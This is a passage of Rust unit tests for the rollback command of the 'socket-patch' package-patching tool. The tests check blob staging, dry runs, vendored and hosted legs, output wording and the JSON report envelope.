        let blobs = socket.join("blobs");
        tokio::fs::create_dir_all(&blobs).await.unwrap();

        // Installed package with BOTH files at their PATCHED bytes (so
        // both would genuinely read their before-blob on restore).
        tokio::fs::write(
            root.join("package.json"),
            r#"{ "name": "gate-two-file-root", "version": "0.0.0" }"#,
        )
        .await
        .unwrap();
        let pkg_dir = root.join("node_modules").join("gatepkg");
        tokio::fs::create_dir_all(&pkg_dir).await.unwrap();
        tokio::fs::write(
            pkg_dir.join("package.json"),
            r#"{ "name": "gatepkg", "version": "1.0.0" }"#,
        )
        .await
        .unwrap();
        tokio::fs::write(pkg_dir.join("index.js"), index_after)
            .await
            .unwrap();
        tokio::fs::write(pkg_dir.join("lib.js"), lib_after)
            .await
            .unwrap();

        // One record, two file rows.
        let mut rec = make_record("uuid-gate");
        rec.files.insert(
            "package/index.js".to_string(),
            PatchFileInfo {
                before_hash: index_before_hash.clone(),
                after_hash: index_after_hash.clone(),
                mode: None,
            },
        );
        rec.files.insert(
            "package/lib.js".to_string(),
            PatchFileInfo {
                before_hash: lib_before_hash.clone(),
                after_hash: lib_after_hash.clone(),
                mode: None,
            },
        );
        let mut patches = HashMap::new();
        patches.insert("pkg:npm/gatepkg@1.0.0".to_string(), rec);
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();

        // Stage ONLY index's before-blob; lib's is deliberately absent.
        tokio::fs::write(blobs.join(&index_before_hash), index_before)
            .await
            .unwrap();

        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored, _not_installed) =
            rollback_patches(&common, &manifest_path, None, false, true, None)
                .await
                .expect("rollback must not error");
        assert!(!success, "the absent lib before-blob must abort offline");
        assert_eq!(results.len(), 1, "got {results:?}");
        let r = &results[0];
        assert_eq!(r.package_key, "pkg:npm/gatepkg@1.0.0");
        assert!(!r.success);
        assert_eq!(
            r.files_verified.len(),
            1,
            "the staged index blob must NOT ride into the abort, got {results:?}"
        );
        let f = &r.files_verified[0];
        assert_eq!(f.file, "package/lib.js");
        assert_eq!(f.status, VerifyRollbackStatus::MissingBlob);
        assert_eq!(f.target_hash.as_deref(), Some(lib_before_hash.as_str()));
        assert!(
            r.error
                .as_deref()
                .is_some_and(|e| e.contains("package/lib.js")),
            "the abort error names the blocking file, got {results:?}"
        );
    }

    /// A dry run over a patch that CREATES a file (empty `beforeHash`
    /// sentinel) must succeed: the throwaway blob stage skips the sentinel
    /// (there is no blob "" to stage) and leaves no litter behind.
    #[tokio::test]
    async fn dry_run_tolerates_created_by_patch_sentinel_rows() {
        use socket_patch_core::hash::git_sha256::compute_git_sha256_from_bytes;

        let index_before: &[u8] = b"sentinel index original\n";
        let index_after: &[u8] = b"sentinel index patched\n";
        let created: &[u8] = b"file created by the patch\n";
        let index_before_hash = compute_git_sha256_from_bytes(index_before);
        let index_after_hash = compute_git_sha256_from_bytes(index_after);
        let created_hash = compute_git_sha256_from_bytes(created);

        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        let socket = root.join(".socket");
        let blobs = socket.join("blobs");
        tokio::fs::create_dir_all(&blobs).await.unwrap();
        tokio::fs::write(
            root.join("package.json"),
            r#"{ "name": "sentinel-root", "version": "0.0.0" }"#,
        )
        .await
        .unwrap();
        let pkg_dir = root.join("node_modules").join("sentinelpkg");
        tokio::fs::create_dir_all(&pkg_dir).await.unwrap();
        tokio::fs::write(
            pkg_dir.join("package.json"),
            r#"{ "name": "sentinelpkg", "version": "1.0.0" }"#,
        )
        .await
        .unwrap();
        tokio::fs::write(pkg_dir.join("index.js"), index_after)
            .await
            .unwrap();
        tokio::fs::write(pkg_dir.join("created.js"), created)
            .await
            .unwrap();

        let mut rec = make_record("uuid-sentinel");
        rec.files.insert(
            "package/index.js".to_string(),
            PatchFileInfo {
                before_hash: index_before_hash.clone(),
                after_hash: index_after_hash,
                mode: None,
            },
        );
        rec.files.insert(
            "package/created.js".to_string(),
            PatchFileInfo {
                before_hash: String::new(), // created-by-patch sentinel
                after_hash: created_hash,
                mode: None,
            },
        );
        let mut patches = HashMap::new();
        patches.insert("pkg:npm/sentinelpkg@1.0.0".to_string(), rec);
        let manifest = PatchManifest {
            patches,
            setup: None,
        };
        let manifest_path = socket.join("manifest.json");
        tokio::fs::write(&manifest_path, serde_json::to_string(&manifest).unwrap())
            .await
            .unwrap();
        tokio::fs::write(blobs.join(&index_before_hash), index_before)
            .await
            .unwrap();

        let common = crate::args::GlobalArgs {
            cwd: root.to_path_buf(),
            offline: true,
            ..crate::args::GlobalArgs::default()
        };
        let (success, results, _vendored, _not_installed) = rollback_patches(
            &common,
            &manifest_path,
            None,
            true, // dry_run
            true, // silent
            None,
        )
        .await
        .expect("dry run must not error");
        assert!(
            success,
            "a created-by-patch row must not fail the dry run, got {results:?}"
        );
        assert_eq!(results.len(), 1, "got {results:?}");
        assert!(results[0].success, "got {results:?}");

        // No `.socket-stage-*` litter, and the real blobs dir is untouched
        // (exactly the one staged before-blob — no phantom "" blob).
        let mut socket_entries: Vec<String> = std::fs::read_dir(&socket)
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        socket_entries.sort();
        assert!(
            socket_entries
                .iter()
                .all(|n| !n.starts_with(".socket-stage")),
            "dry-run must clean up its blob stage, found {socket_entries:?}"
        );
        let blob_entries: Vec<String> = std::fs::read_dir(&blobs)
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .collect();
        assert_eq!(
            blob_entries,
            vec![index_before_hash],
            "the committable blobs dir must be untouched by a dry run"
        );
    }

    /// The vendored leg tolerates a key with no ledger entry: the scope
    /// resolver guarantees keys exist, but a divergent ledger must skip
    /// the key silently (the lookup-miss `continue`) rather than panic or
    /// fail the leg — every outcome array stays empty.
    #[tokio::test]
    async fn run_vendored_leg_skips_keys_missing_from_ledger() {
        let common = crate::args::GlobalArgs::default();
        let mut state = socket_patch_core::vendor::VendorState::new();
        let out = run_vendored_leg(
            &common,
            &["pkg:npm/ghost@1.0.0".to_string()],
            &mut state,
            false,
        )
        .await;
        assert!(
            out.reverted.is_empty()
                && out.preserved.is_empty()
                && out.kept.is_empty()
                && out.failed.is_empty()
                && out.warnings.is_empty(),
            "an unknown ledger key must be a silent no-op: reverted={:?} \
             preserved={:?} kept={:?} failed={:?} warnings={:?}",
            out.reverted,
            out.preserved,
            out.kept,
            out.failed,
            out.warnings
        );
        assert!(
            state.entries.is_empty(),
            "the ledger must be untouched, got {:?}",
            state.entries.keys().collect::<Vec<_>>()
        );
    }

    // ── human output formatters ──────────────────────────────────────────

    fn rb(purl: &str, path: &str, status: VerifyRollbackStatus, rolled: bool) -> RollbackResult {
        RollbackResult {
            package_key: purl.to_string(),
            package_path: path.to_string(),
            success: true,
            files_verified: vec![VerifyRollbackResult {
                file: "index.js".to_string(),
                status,
                message: None,
                current_hash: None,
                expected_hash: None,
                target_hash: None,
            }],
            files_rolled_back: if rolled {
                vec!["index.js".to_string()]
            } else {
                Vec::new()
            },
            error: None,
            sidecar: None,
        }
    }

    #[test]
    fn join_clauses_is_an_english_list() {
        let c = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(join_clauses(&[]), "");
        assert_eq!(join_clauses(&c(&["a"])), "a");
        assert_eq!(join_clauses(&c(&["a", "b"])), "a and b");
        assert_eq!(join_clauses(&c(&["a", "b", "c"])), "a, b, and c");
        assert_eq!(as_question(""), "");
        assert_eq!(as_question("roll back"), "Roll back?");
        assert_eq!(as_question("éclair"), "Éclair?");
    }

    #[test]
    fn rollback_prompt_singular_plural_and_clauses() {
        assert_eq!(
            rollback_prompt(1, 0, 0, 0),
            "Roll back 1 patch and remove it from the local manifest?"
        );
        assert_eq!(
            rollback_prompt(2, 0, 0, 0),
            "Roll back 2 patches and remove them from the local manifest?"
        );
        // Never "..., and restore" after an inner "and".
        assert_eq!(
            rollback_prompt(1, 0, 1, 0),
            "Roll back 1 patch, remove it from the local manifest, and restore 1 hosted \
             package to the upstream registry?"
        );
        assert_eq!(
            rollback_prompt(0, 0, 3, 0),
            "Restore 3 hosted packages to the upstream registry?"
        );
        assert_eq!(
            rollback_prompt(0, 1, 0, 0),
            "Delete 1 vendored artifact and its ledger record?"
        );
        assert_eq!(
            rollback_prompt(0, 2, 0, 0),
            "Delete 2 vendored artifacts and their ledger records?"
        );
        assert_eq!(
            rollback_prompt(0, 1, 0, 1),
            "Delete 1 vendored artifact and its ledger record and delete 1 orphaned \
             vendored dir with no ledger record?"
        );
    }

    #[test]
    fn rollback_failure_line() {
        assert_eq!(
            format_rollback_failure("pkg:npm/a@1", "boom"),
            "Error: Failed to roll back pkg:npm/a@1: boom"
        );
    }

    #[test]
    fn rollback_failed_closing_line() {
        assert_eq!(
            format_rollback_failed(false),
            "Error: Some patches could not be rolled back."
        );
        assert_eq!(
            format_rollback_failed(true),
            "Error: Some patches cannot be rolled back."
        );
    }

    /// Dropping the record of a package the crawl did not find leaves a
    /// possibly patched copy tracked by nothing: the note says so and
    /// names the remedy, and is absent when no such record is dropped.
    #[test]
    fn not_installed_note_says_what_dropping_the_record_leaves() {
        assert_eq!(format_not_installed_note(0, false), None);
        assert_eq!(
            format_not_installed_note(1, false).as_deref(),
            Some(
                "Nothing was restored for it and its record was removed: a copy this run \
                 did not find stays patched until the package is reinstalled."
            )
        );
        assert_eq!(
            format_not_installed_note(3, true).as_deref(),
            Some(
                "Nothing was restored for them and their records would be removed: copies \
                 this run did not find stay patched until the packages are reinstalled."
            )
        );
    }

    #[test]
    fn dry_run_counts_block() {
        let p = Path::new("/p");
        let results = vec![
            rb("pkg:npm/a@1", "/p/a", VerifyRollbackStatus::Ready, false),
            rb(
                "pkg:npm/b@1",
                "/p/b",
                VerifyRollbackStatus::AlreadyOriginal,
                false,
            ),
        ];
        assert_eq!(
            format_rollback_dry_run_counts(&results, p),
            vec![
                "",
                "Rollback verification complete:",
                "  1 package can be rolled back",
                "  1 package already in original state",
            ]
        );
        // Failures carry their reason: a dry run has no other report.
        let mut failed = rb(
            "pkg:npm/c@1",
            "/p/c",
            VerifyRollbackStatus::HashMismatch,
            false,
        );
        failed.success = false;
        failed.error = Some("holds neither content".into());
        let mut other = failed.clone();
        other.package_key = "pkg:npm/d@1".into();
        assert_eq!(
            format_rollback_dry_run_counts(&[failed, other], p),
            vec![
                "",
                "Rollback verification complete:",
                "  0 packages can be rolled back",
                "  2 packages cannot be rolled back",
                "",
                "Failed to roll back:",
                "  pkg:npm/c@1: holds neither content",
                "  pkg:npm/d@1: holds neither content",
                // The ways out, once for both packages.
                "",
                "A file that holds neither content was edited, or is another build's; nothing \
                 here can restore it:",
                "  Reinstall the package to get the published files back, then roll back again.",
                "  Or drop the record and leave the files as they are: `socket-patch remove \
                 <purl> --skip-rollback`.",
            ]
        );
        assert_eq!(format_rollback_dry_run_counts(&[], p).len(), 3);
    }

    #[test]
    fn dry_run_counts_each_package_once_across_copies() {
        // Two installed copies of one purl: "1 package", matching apply.
        let results = vec![
            rb(
                "pkg:npm/nuxt@4.5.0",
                "/p/node_modules/nuxt",
                VerifyRollbackStatus::Ready,
                false,
            ),
            rb(
                "pkg:npm/nuxt@4.5.0",
                "/p/node_modules/vite/node_modules/nuxt",
                VerifyRollbackStatus::Ready,
                false,
            ),
        ];
        assert_eq!(
            format_rollback_dry_run_counts(&results, Path::new("/p"))[2],
            "  1 package can be rolled back"
        );
        assert_eq!(
            tally_rollback_results(&results),
            RollbackTally {
                can_roll_back: 1,
                ..RollbackTally::default()
            }
        );
    }

    #[test]
    fn handled_in_place_covers_restored_restorable_and_original() {
        let restored = rb("pkg:npm/a@1", "/p/a", VerifyRollbackStatus::Ready, true);
        let dry = rb("pkg:npm/b@1", "/p/b", VerifyRollbackStatus::Ready, false);
        let orig = rb(
            "pkg:npm/c@1",
            "/p/c",
            VerifyRollbackStatus::AlreadyOriginal,
            false,
        );
        let mut failed = rb(
            "pkg:npm/d@1",
            "/p/d",
            VerifyRollbackStatus::HashMismatch,
            false,
        );
        failed.success = false;
        let mut empty = rb("pkg:npm/e@1", "/p/e", VerifyRollbackStatus::Ready, false);
        empty.files_verified.clear();
        let all = [restored, dry, orig, failed, empty];
        let got = handled_in_place(&all);
        let mut got: Vec<&str> = got.into_iter().collect();
        got.sort();
        assert_eq!(got, vec!["pkg:npm/a@1", "pkg:npm/b@1", "pkg:npm/c@1"]);
    }

    #[test]
    fn tally_buckets_per_package() {
        let done = rb("pkg:npm/a@1", "/p/a1", VerifyRollbackStatus::Ready, true);
        let done_twin = rb(
            "pkg:npm/a@1",
            "/p/a2",
            VerifyRollbackStatus::AlreadyOriginal,
            false,
        );
        let orig = rb(
            "pkg:npm/b@1",
            "/p/b",
            VerifyRollbackStatus::AlreadyOriginal,
            false,
        );
        let ok_copy = rb("pkg:npm/c@1", "/p/c1", VerifyRollbackStatus::Ready, true);
        let mut bad_copy = rb(
            "pkg:npm/c@1",
            "/p/c2",
            VerifyRollbackStatus::HashMismatch,
            false,
        );
        bad_copy.success = false;
        assert_eq!(
            tally_rollback_results(&[done, done_twin, orig, ok_copy, bad_copy]),
            RollbackTally {
                rolled_back: 1,
                can_roll_back: 1,
                already: 1,
                failed: 1,
            }
        );
        assert_eq!(tally_rollback_results(&[]), RollbackTally::default());
    }

    #[test]
    fn results_block_names_duplicate_copies_and_failures_once() {
        let results = vec![
            rb(
                "pkg:npm/nuxt@4.5.0",
                "/p/node_modules/nuxt",
                VerifyRollbackStatus::Ready,
                true,
            ),
            rb(
                "pkg:npm/nuxt@4.5.0",
                "/p/node_modules/vite/node_modules/nuxt",
                VerifyRollbackStatus::Ready,
                true,
            ),
            rb(
                "pkg:npm/ok@1",
                "/p/node_modules/ok",
                VerifyRollbackStatus::AlreadyOriginal,
                false,
            ),
        ];
        let plain = crate::ui::Style::PLAIN;
        assert_eq!(
            format_rollback_results(&results, Path::new("/p"), plain),
            vec![
                "",
                "Rolled back 2 packages:",
                "  pkg:npm/nuxt@4.5.0 (node_modules/nuxt)",
                "  pkg:npm/nuxt@4.5.0 (node_modules/vite/node_modules/nuxt)",
                "  pkg:npm/ok@1 (already original)",
            ]
        );
        // Where the terminal shows glyphs, a check mark takes the first
        // column of each package's line.
        let fancy = crate::ui::Style {
            color: true,
            glyphs: true,
        };
        let marked: Vec<String> = format_rollback_results(&results, Path::new("/p"), fancy)
            .iter()
            .map(|line| crate::ui::strip_ansi(line))
            .collect();
        assert_eq!(marked[2], "✔ pkg:npm/nuxt@4.5.0 (node_modules/nuxt)");
        assert_eq!(marked[4], "✔ pkg:npm/ok@1 (already original)");
        // The manifest removal names its purls only when the block above
        // did not.
        let removed = |purls: &[&str]| purls.iter().map(|p| p.to_string()).collect::<Vec<_>>();
        assert!(removal_already_listed(
            &results,
            &removed(&["pkg:npm/nuxt@4.5.0", "pkg:npm/ok@1"])
        ));
        assert!(!removal_already_listed(
            &results,
            &removed(&["pkg:npm/nuxt@4.5.0", "pkg:npm/gone@1"])
        ));
        let mut failed = rb(
            "pkg:npm/x@1",
            "/p/x",
            VerifyRollbackStatus::HashMismatch,
            false,
        );
        failed.success = false;
        failed.error = Some("modified".into());
        assert_eq!(
            format_rollback_results(&[failed], Path::new("/p"), plain),
            vec![
                "",
                "Failed to roll back:",
                "  pkg:npm/x@1: modified",
                // Its file holds neither content: the ways out follow.
                "",
                "A file that holds neither content was edited, or is another build's; nothing \
                 here can restore it:",
                "  Reinstall the package to get the published files back, then roll back again.",
                "  Or drop the record and leave the files as they are: `socket-patch remove \
                 <purl> --skip-rollback`.",
            ]
        );
        assert!(format_rollback_results(&[], Path::new("/p"), plain).is_empty());
    }

    #[test]
    fn preserved_note_names_only_what_was_kept() {
        assert_eq!(
            format_preserved_note(1, 0),
            "Manifest entry preserved (--preserve-state); re-apply with `socket-patch apply`."
        );
        assert_eq!(
            format_preserved_note(1, 1),
            "Manifest entry and vendored artifact preserved (--preserve-state); re-apply \
             with `socket-patch apply` or `socket-patch vendor`."
        );
        assert_eq!(
            format_preserved_note(2, 2),
            "Manifest entries and vendored artifacts preserved (--preserve-state); re-apply \
             with `socket-patch apply` or `socket-patch vendor`."
        );
    }

    #[test]
    fn gc_freed_uses_human_bytes() {
        assert_eq!(
            format_gc_freed(336161, false),
            "Freed 328.28 KB of unused blobs and archives"
        );
        assert_eq!(
            format_gc_freed(12, true),
            "Would free 12 B of unused blobs and archives"
        );
    }

    #[test]
    fn reinstall_note_tense_and_number() {
        assert_eq!(
            format_reinstall_note(1, false, ReinstallAdvised::default()),
            "Note: 1 unwired package keeps its patched bytes in installed trees until the \
             next package-manager install."
        );
        assert_eq!(
            format_reinstall_note(2, true, ReinstallAdvised::default()),
            "Note: 2 unwired packages would keep their patched bytes in installed trees \
             until the next package-manager install."
        );
    }

    /// #764: next to a Bun advisory the generic note must not imply that
    /// any install refreshes the copy.
    #[test]
    fn reinstall_note_defers_to_the_bun_advisory() {
        assert_eq!(
            format_reinstall_note(
                1,
                false,
                ReinstallAdvised {
                    bun: true,
                    ..Default::default()
                }
            ),
            "Note: 1 unwired package keeps its patched bytes in installed trees until the \
             next package-manager install (Bun: a plain `bun install` keeps them; run \
             `bun install --force`)."
        );
        assert!(bun_reinstall_advised(
            ["cleanup_failed", "vendor_bun_reinstall_required"].into_iter()
        ));
        assert!(bun_reinstall_advised(
            ["redirect_bun_reinstall_required"].into_iter()
        ));
        assert!(!bun_reinstall_advised(
            ["redirect_vlt_reinstall_required"].into_iter()
        ));
    }

    /// The `RECORD` warning of restored packages is one line that names
    /// them as `apply` names them: by the purl in display form, not by the
    /// manifest key (`1.0%2Bcpu`). Two copies of one package name it once;
    /// an error-severity record is the package's failure, printed with it.
    #[test]
    fn sidecar_warning_lines_name_the_packages_by_their_display_purls() {
        use socket_patch_core::patch::sidecars::{
            SidecarAdvisory, SidecarAdvisoryCode, SidecarRecord, SidecarSeverity,
        };
        let restored = |purl: &str, path: &str, severity| RollbackResult {
            package_key: purl.to_string(),
            package_path: path.to_string(),
            success: true,
            files_verified: Vec::new(),
            files_rolled_back: vec!["foo/mod.py".to_string()],
            error: None,
            sidecar: Some(SidecarRecord {
                purl: purl.to_string(),
                ecosystem: "pypi".to_string(),
                files: Vec::new(),
                advisory: Some(SidecarAdvisory {
                    code: SidecarAdvisoryCode::PypiRecordStale,
                    severity,
                    message: "PyPI: .dist-info/RECORD could not be put back.".to_string(),
                }),
            }),
        };
        let warning = SidecarSeverity::Warning;
        let results = [
            restored("pkg:pypi/foo@1.0%2Bcpu", "/venv-a", warning),
            restored("pkg:pypi/foo@1.0%2Bcpu", "/venv-b", warning),
            restored("pkg:pypi/bar@2.0", "/venv-a", warning),
            restored("pkg:pypi/baz@3.0", "/venv-a", SidecarSeverity::Error),
            failed_rb("pkg:pypi/qux@4.0"),
        ];
        assert_eq!(
            sidecar_warning_lines(&results),
            [
                "2 packages (pkg:pypi/foo@1.0+cpu, pkg:pypi/bar@2.0): PyPI: .dist-info/RECORD \
              could not be put back."
            ]
        );
        assert_eq!(
            sidecar_warning_lines(&results[..2]),
            ["pkg:pypi/foo@1.0+cpu: PyPI: .dist-info/RECORD could not be put back."]
        );
        // For an envelope without `sidecars[]`: one warning per package,
        // under the advisory's code, the package by its manifest key.
        let coded = |purl: &str| {
            (
                "pypi_record_stale".to_string(),
                format!("{purl}: PyPI: .dist-info/RECORD could not be put back."),
            )
        };
        assert_eq!(
            sidecar_run_warnings(&results),
            [coded("pkg:pypi/foo@1.0%2Bcpu"), coded("pkg:pypi/bar@2.0")]
        );

        // Only a `RECORD` warning: another ecosystem's advisory is not
        // printed by `rollback` or `remove`, whatever its severity.
        let mut gem = restored("pkg:gem/rails@7.1.0", "/gems/rails-7.1.0", warning);
        if let Some(advisory) = gem.sidecar.as_mut().and_then(|r| r.advisory.as_mut()) {
            advisory.code = SidecarAdvisoryCode::GemBundleInstallReverts;
        }
        let gem = [gem];
        assert!(sidecar_warning_lines(&gem).is_empty());
        assert!(sidecar_run_warnings(&gem).is_empty());
    }

    // ── v5.0 envelope (build_rollback_envelope) ─────────────────────────

    fn failed_rb(purl: &str) -> RollbackResult {
        RollbackResult {
            package_key: purl.to_string(),
            package_path: "/p/bad".to_string(),
            success: false,
            files_verified: vec![VerifyRollbackResult {
                file: "index.js".to_string(),
                status: VerifyRollbackStatus::HashMismatch,
                message: Some("drifted".to_string()),
                current_hash: Some("c".to_string()),
                expected_hash: Some("e".to_string()),
                target_hash: None,
            }],
            files_rolled_back: Vec::new(),
            error: Some("cannot roll back index.js: drifted".to_string()),
            sidecar: None,
        }
    }

    fn report<'a>(
        dry_run: bool,
        success: bool,
        manifest: &'a PatchManifest,
        results: &'a [RollbackResult],
        vendored: &'a VendoredLegOutcome,
        hosted: &'a HostedLegOutcome,
    ) -> RollbackReport<'a> {
        RollbackReport {
            dry_run,
            success,
            manifest,
            results,
            not_installed: &[],
            unsupported_skips: &[],
            invalid_keys: &[],
            project_owned: &[],
            vendored,
            vendor_entries: &[],
            hosted,
            hosted_pins: &[],
            contested: None,
            removed: &[],
            gc: None,
            warnings: &[],
            paths: &[],
        }
    }

    /// Every top-level key, status and event action/errorCode is from the
    /// shared vocabulary, and `summary` equals the event counts.
    fn assert_envelope_invariants(v: &serde_json::Value) {
        assert_eq!(v["command"], "rollback", "{v}");
        let allowed = [
            "command",
            "status",
            "dryRun",
            "events",
            "summary",
            "error",
            "sidecars",
            "warnings",
            "vex",
            "gc",
            "hosted",
            "paths",
            "path",
            "legacyRedirectLedgerRemoved",
        ];
        for key in v.as_object().unwrap().keys() {
            assert!(allowed.contains(&key.as_str()), "unexpected key {key}: {v}");
            assert!(!key.contains('_'), "snake_case key {key}");
        }
        assert!(!v["status"].as_str().unwrap().contains('_'), "{v}");
        let events = v["events"].as_array().unwrap();
        for action in [
            "discovered",
            "downloaded",
            "applied",
            "updated",
            "skipped",
            "failed",
            "removed",
            "verified",
            "rebuilt",
            "rolledBack",
        ] {
            let n = events.iter().filter(|e| e["action"] == action).count();
            assert_eq!(v["summary"][action], n, "summary.{action}: {v}");
        }
    }

    #[test]
    fn envelope_maps_every_leg_to_events() {
        let mut manifest = PatchManifest::new();
        manifest
            .patches
            .insert("pkg:npm/a@1.0.0".to_string(), make_record("uuid-a"));
        let results = vec![
            rb("pkg:npm/a@1.0.0", "/p/a", VerifyRollbackStatus::Ready, true),
            rb(
                "pkg:npm/o@1.0.0",
                "/p/o",
                VerifyRollbackStatus::AlreadyOriginal,
                false,
            ),
            failed_rb("pkg:npm/bad@1.0.0"),
        ];
        let vendored = VendoredLegOutcome {
            reverted: vec!["pkg:npm/v@1.0.0".to_string()],
            preserved: vec!["pkg:npm/vp@1.0.0".to_string()],
            kept: vec![("pkg:npm/vk@1.0.0".to_string(), "drifted".to_string())],
            failed: vec![(
                "pkg:npm/vf@1.0.0".to_string(),
                "vendor_revert_failed",
                "boom".to_string(),
            )],
            warnings: Vec::new(),
            upstream_installs: Default::default(),
            orphans_removed: Vec::new(),
        };
        let hosted = HostedLegOutcome {
            reverted: vec!["pkg:npm/h@1.0.0".to_string()],
            failed: vec![
                ("pkg:npm/hf@1.0.0".to_string(), "refused".to_string()),
                (WRITE_FAILURE_KEY.to_string(), "disk full".to_string()),
            ],
            edited_files: ["package-lock.json".to_string()].into(),
            ..Default::default()
        };
        let not_installed = vec!["pkg:npm/gone@1.0.0".to_string()];
        let removed = vec!["pkg:npm/a@1.0.0".to_string()];
        let warnings = vec![("reinstall_required".to_string(), "x".to_string())];
        let gc = GcReport {
            removed_blobs: 1,
            bytes_freed: 42,
            ..Default::default()
        };
        let env = build_rollback_envelope(&RollbackReport {
            not_installed: &not_installed,
            project_owned: &[],
            removed: &removed,
            warnings: &warnings,
            gc: Some(gc),
            ..report(false, false, &manifest, &results, &vendored, &hosted)
        });
        let v = env.to_value();
        assert_envelope_invariants(&v);
        assert_eq!(v["status"], "partialFailure");
        assert!(v.get("error").is_none());
        assert_eq!(v["summary"]["rolledBack"], 4, "a, v, vp, h: {v}");
        assert_eq!(v["summary"]["failed"], 5, "bad, vk, vf, hf, files: {v}");
        assert_eq!(
            v["summary"]["skipped"], 2,
            "already original + not installed"
        );
        assert_eq!(v["summary"]["removed"], 1);
        assert_eq!(v["summary"]["bytesFreed"], 42);
        assert_eq!(v["gc"]["removedBlobs"], 1);
        assert_eq!(v["hosted"]["editedFiles"], 1);
        assert_eq!(v["paths"], serde_json::json!([]));
        assert_eq!(v["warnings"][0]["code"], "reinstall_required");

        let events = v["events"].as_array().unwrap();
        let find = |action: &str, purl: &str| {
            events
                .iter()
                .find(|e| e["action"] == action && e["purl"] == purl)
                .unwrap_or_else(|| panic!("no {action} {purl}: {v}"))
        };
        let a = find("rolledBack", "pkg:npm/a@1.0.0");
        assert_eq!(a["uuid"], "uuid-a");
        assert_eq!(a["files"][0]["path"], "index.js");
        assert_eq!(a["details"]["path"], "/p/a");
        assert!(
            a["details"].get("mode").is_none(),
            "agent events carry no mode"
        );
        assert_eq!(
            find("skipped", "pkg:npm/o@1.0.0")["errorCode"],
            "already_original"
        );
        let bad = find("failed", "pkg:npm/bad@1.0.0");
        assert_eq!(bad["errorCode"], "hash_mismatch");
        assert_eq!(bad["details"]["filesVerified"][0]["status"], "hashMismatch");
        assert_eq!(
            find("skipped", "pkg:npm/gone@1.0.0")["errorCode"],
            "package_not_installed"
        );
        assert_eq!(
            find("rolledBack", "pkg:npm/v@1.0.0")["details"]["mode"],
            "vendored"
        );
        let vp = find("rolledBack", "pkg:npm/vp@1.0.0");
        assert_eq!(vp["details"]["mode"], "vendored");
        assert_eq!(vp["details"]["preserved"], true);
        assert_eq!(
            find("failed", "pkg:npm/vk@1.0.0")["errorCode"],
            "vendor_revert_kept"
        );
        assert_eq!(
            find("failed", "pkg:npm/vf@1.0.0")["errorCode"],
            "vendor_revert_failed"
        );
        assert_eq!(
            find("rolledBack", "pkg:npm/h@1.0.0")["details"]["mode"],
            "hosted"
        );
        assert_eq!(
            find("failed", "pkg:npm/hf@1.0.0")["errorCode"],
            "hosted_restore_refused"
        );
        let write = events
            .iter()
            .find(|e| e["errorCode"] == "hosted_write_failed")
            .expect("artifact-level write failure");
        assert!(write.get("purl").is_none());
        let removed = find("removed", "pkg:npm/a@1.0.0");
        assert_eq!(removed["details"]["manifest"], true);
    }

    #[test]
    fn envelope_dry_run_previews_are_verified() {
        let manifest = PatchManifest::new();
        let results = vec![rb(
            "pkg:npm/a@1.0.0",
            "/p/a",
            VerifyRollbackStatus::Ready,
            false,
        )];
        let vendored = VendoredLegOutcome {
            reverted: vec!["pkg:npm/v@1.0.0".to_string()],
            ..Default::default()
        };
        let hosted = HostedLegOutcome {
            reverted: vec!["pkg:npm/h@1.0.0".to_string()],
            ..Default::default()
        };
        let removed = vec!["pkg:npm/a@1.0.0".to_string()];
        let env = build_rollback_envelope(&RollbackReport {
            removed: &removed,
            ..report(true, true, &manifest, &results, &vendored, &hosted)
        });
        let v = env.to_value();
        assert_envelope_invariants(&v);
        assert_eq!(v["status"], "success");
        assert_eq!(v["dryRun"], true);
        assert_eq!(v["summary"]["verified"], 4, "{v}");
        assert_eq!(v["summary"]["rolledBack"], 0);
        assert_eq!(v["summary"]["removed"], 0);
        assert_eq!(v["events"][0]["files"][0]["path"], "index.js");
        assert!(v.get("gc").is_none());
    }

    #[test]
    fn envelope_total_failure_is_rollback_failed_error() {
        let manifest = PatchManifest::new();
        let results = vec![failed_rb("pkg:npm/bad@1.0.0")];
        let vendored = VendoredLegOutcome::default();
        let hosted = HostedLegOutcome::default();
        let v = build_rollback_envelope(&report(
            false, false, &manifest, &results, &vendored, &hosted,
        ))
        .to_value();
        assert_envelope_invariants(&v);
        assert_eq!(v["status"], "error");
        assert_eq!(v["error"]["code"], "rollback_failed");
        assert_eq!(v["summary"]["failed"], 1);
        // The failed event survives beside the top-level error.
        assert_eq!(v["events"][0]["action"], "failed");
    }

    #[test]
    fn envelope_run_level_failure_is_partial_without_events() {
        // A corrupt vendor ledger / failed manifest write: no event, exit 1.
        let manifest = PatchManifest::new();
        let vendored = VendoredLegOutcome::default();
        let hosted = HostedLegOutcome::default();
        let warnings = vec![("vendor_state_unreadable".to_string(), "bad".to_string())];
        let v = build_rollback_envelope(&RollbackReport {
            warnings: &warnings,
            ..report(false, false, &manifest, &[], &vendored, &hosted)
        })
        .to_value();
        assert_envelope_invariants(&v);
        assert_eq!(v["status"], "partialFailure");
        assert!(v.get("error").is_none());
    }

    #[test]
    fn envelope_contested_wiring_is_an_artifact_failure() {
        let manifest = PatchManifest::new();
        let results = vec![rb(
            "pkg:npm/a@1.0.0",
            "/p/a",
            VerifyRollbackStatus::Ready,
            true,
        )];
        let vendored = VendoredLegOutcome::default();
        let hosted = HostedLegOutcome::default();
        let v = build_rollback_envelope(&RollbackReport {
            contested: Some("cannot attribute"),
            ..report(false, false, &manifest, &results, &vendored, &hosted)
        })
        .to_value();
        assert_envelope_invariants(&v);
        assert_eq!(v["status"], "partialFailure");
        let e = &v["events"][1];
        assert_eq!(e["action"], "failed");
        assert_eq!(e["errorCode"], "hosted_wiring_contested");
        assert_eq!(e["details"]["mode"], "hosted");
    }

    #[test]
    fn error_envelope_is_a_full_envelope() {
        let v = error_envelope(true, EnvelopeError::new("patch_not_found", "nope")).to_value();
        assert_envelope_invariants(&v);
        assert_eq!(v["status"], "error");
        assert_eq!(v["dryRun"], true);
        assert_eq!(v["events"], serde_json::json!([]));
